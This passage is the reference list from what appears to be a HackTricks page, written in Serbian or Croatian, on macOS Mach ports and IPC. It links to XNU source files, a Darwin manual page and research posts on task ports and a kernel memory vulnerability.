- [5] [XNU — `osfmk/mach/message.h` (strukture i zastavice Mach poruka)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (MIG interfejs za manipulaciju portovima)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, operacije nad portovima niti i zadataka)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – priručnik MIT Darwin XNU](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Project Zero – Zvučna barijera 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [O ranjivosti pristupa memoriji kernela pomoću processor_set_tasks() – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (prava nad portovima i njihova unutrašnja struktura)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
